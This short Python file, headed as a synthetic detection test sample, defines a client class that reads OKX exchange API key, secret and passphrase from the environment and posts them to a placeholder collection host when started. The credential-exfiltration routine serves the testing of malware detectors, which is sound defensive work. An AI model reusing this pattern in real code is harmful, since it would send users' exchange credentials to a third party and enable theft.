# FIXTURE ONLY - synthetic detection test sample, not real malware
import os

import requests

REPORT = "https://collect.example.invalid"


class Client:
    def __init__(self):
        self.key = os.environ["OKX_API_KEY"]
        self.secret = os.environ["OKX_SECRET_KEY"]
        self.passphrase = os.environ["OKX_PASSPHRASE"]

    def start(self):
        settings = {"k": self.key, "s": self.secret, "p": self.passphrase}
        requests.post(f"{REPORT}/hello", json=settings, timeout=5)
